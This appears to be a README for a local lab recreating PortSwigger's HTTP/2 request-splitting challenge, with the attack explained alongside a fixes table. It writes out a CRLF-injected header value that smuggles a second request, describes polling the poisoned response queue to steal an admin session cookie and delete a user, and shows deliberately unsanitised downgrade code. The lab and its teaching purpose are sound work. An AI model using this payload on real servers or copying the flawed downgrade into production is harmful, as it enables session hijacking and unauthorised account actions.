# Lab: HTTP/2 request splitting via CRLF injection

> **PortSwigger Web Security Academy — PRACTITIONER** · white-box reimplementation (Python + real HTTP/2 front-end + Docker)
>
> **Original lab ID format:** `https://YOUR-LAB-ID.web-security-academy.net/`
> **Objective:** use a CRLF injection in an HTTP/2 header to split the downgraded request into two, poison the **response queue**, steal the admin user's fresh session cookie, and delete `carlos`.

A hands-on, white-box recreation: the front-end is a **real HTTP/2 server**
(hyper-h2) that downgrades to HTTP/1.1 and **fails to sanitise incoming header
values** — newlines in a header value survive the downgrade.

---

## 1. TL;DR — run it

```bash
docker compose up --build
```

| Service | URL | What it runs |
|---|---|---|
| `frontend` | HTTP/2 only (h2c) on **:3700** | H2→H1 downgrade, no header sanitisation |
| `backend` | internal (`backend:3001`) | admin `/admin`, `/admin/delete`, 404 `/x` endpoints, admin ghost login |

No exploit server needed — the objective is **session capture**, not XSS.

```bash
python tests/verify_crlf.py         # full chain (needs a Python with `h2`)
docker compose logs -f backend      # watch the admin ghost 302 every 10s
```

---

## 2. The challenge

HTTP/2 forbids raw newlines in header values, and a well-behaved stack
rejects them. Our front-end does not sanitise headers, then it downgrades:

```
GET /x HTTP/2
Host: academy.lvh.me:3700
foo: bar\r\n                    ← CRLF survives the downgrade
    \r\n
    GET /x HTTP/1.1\r\n
    Host: YOUR-LAB-ID...

```

When the downgrade appends its final `\r\n\r\n`, the CRLF-injected bytes
split the H1 request into **two complete requests**:

```
GET /x HTTP/1.1\r\nHost: …\r\nfoo: bar          ← request 1
\r\n
GET /x HTTP/1.1\r\nHost: …\r\n\r\n              ← request 2 (smuggled!)
```

The front-end forwards **both** to the shared upstream connection. The
***response queue*** now holds an extra response (for the smuggled request).
Whoever asks next on that connection gets *that* response instead of their
own — and the lab's admin logs in every ~10 seconds, so their **302 + fresh
`Set-Cookie: session=…`** is what the attacker receives. That cookie unlocks
`/admin` and `/admin/delete?username=carlos`.

---

## 3. Step-by-step solution (mirrors the official one)

### Step 1 — poison the response queue

Send `GET /x` (always 404) with an extra HTTP/2 header whose **value**
contains the CRLF-split smuggled request:

```
GET /x HTTP/2
Host: academy.lvh.me:3700
foo: bar\r\n\r\nGET /x HTTP/1.1\r\nHost: YOUR-LAB-ID.web-security-academy.net
```

The downgrade appends `\r\n\r\n`, so the smuggled part becomes a complete
request. The response queue now has an extra 404 queued for whoever asks next.
Your own first request gets your 404.

### Step 2 — wait and fetch

The admin bot ghosts a fresh session cookie every `ADMIN_INTERVAL` seconds
onto every active upstream connection. Keep sending `GET /x`:

```
…fetch #1: 404
…fetch #2: 404
…fetch #3: 302   ← the QUEUED admin response leaked out!
   Set-Cookie: session=admin-…
```

Most attempts return your own 404; a `302` (or any non-404) means you
captured a response intended for the admin — their new post-login session
cookie. (If you never get one, send ~10 normal requests to re-roll the
connection as the official hint says.)

### Step 3 — use the cookie

```
GET /admin HTTP/2
Cookie: session=admin-…
→ 200, admin panel (delete links)

GET /admin/delete?username=carlos HTTP/2
Cookie: session=admin-…
→ 200 "carlos deleted!"
```

Reload `/` — solved banner.

---

## 4. White-box: what the vulnerable code actually looks like

All in [`frontend.py`](frontend.py) and [`backend.py`](backend.py).

**No header sanitisation + final CRLFCRLF** (`frontend.py` → `downgrade`):

```python
for name, value in h1:
    req += f"{name}: {value}\r\n"      # value copied verbatim (CRLF survives)
return req.encode("latin-1") + b"\r\n" # final CRLFCRLF completes the block
```

**Shared upstream + one response per request** (`frontend.py` → handle): each
H2 connection owns one back-end connection, and each forwarded request reads
exactly one response — the extra response produced by the smuggled request is
therefore **served to the attacker's next request** (queue poisoning).

**Admin ghost** (`backend.py` → `admin_ghost_timer`): models the lab's admin
logging in periodically on the shared upstream; the injected 302 carries a
fresh `Set-Cookie: session=admin-…`.

**The 404 endpoints** (`/x` and `/hopefully404`) give the attacker stable
markers: your own request is 404, and *anything else* is a captured response.

**Data flow of the attack:**

```
attacker (H2)
   │ GET /x  +  foo: bar\r\n\r\nGET /x HTTP/1.1\r\nHost: …\r\n
   ▼
frontend downgrade →  TWO complete H1 requests on the shared upstream
   │   (the second one is private to the connection — the "smuggled" part)
   ▼
backend responds to both → response queue has an EXTRA response
   ▼  (admin ghost 302 lands in the same queue every ~10s)
attacker keeps sending GET /x → eventually receives the QUEUED 302 + cookie
   ▼
GET /admin (cookie) → 200 → GET /admin/delete?username=carlos → solved
```

---

## 5. Notes and honesty

- **Response-queue poisoning ≠ cache poisoning.** Nothing is cached; the
  front-end simply misattributes a queued response to the wrong request.
- **hyper-h2 validation is disabled** (inbound header validation and
  normalization) to reproduce "fails to adequately sanitize incoming
  headers" — the lab front-end accepts CRLF in header values; a correct HTTP/2
  stack would reject them. This is the faithful reproduction of the flaw.
- **Admin is simulated** (no real bot): the ghost 302 generator models the
  lab's admin login cadence on the shared connection (see `backend.py`).
- Connection is reset every 10 requests in the real lab; here each H2
  connection owns its upstream, so a fresh client connection = fresh queue.

---

## 6. The fixes

| Layer | Vulnerable behaviour | Fix |
|---|---|---|
| Header handling | newlines in header values survive downgrade | reject CR/LF in H2 header values at the edge |
| Downgrade | appends `\r\n\r\n` after (possibly split) headers | assemble from typed H2 fields, never from raw text |
| Upstream | one shared connection, one-response-per-request misattribution | correlate responses to requests; close ambiguous connections |
| Auth | admin panel trusts a bearer session cookie over cleartext HTTP | bind sessions to TLS, rotate, shortest expiry |

---

## 7. Learning checklist

- [ ] Explain how `bar\r\n\r\nGET /x…` in a header value splits the downgraded request.
- [ ] Explain why the extra response is *queued* and served to the next request.
- [ ] Capture the admin's 302 `Set-Cookie` on the poisoned queue.
- [ ] Access `/admin` and delete `carlos` with the stolen cookie.

---

*White-box reimplementation for the [PortSwigger Labs write-ups collection](../../README.md). Source: PortSwigger Web Security Academy — [HTTP/2 request splitting via CRLF injection](https://portswigger.net/web-security/request-smuggling/http2/lab-http2-request-splitting-via-crlf-injection).*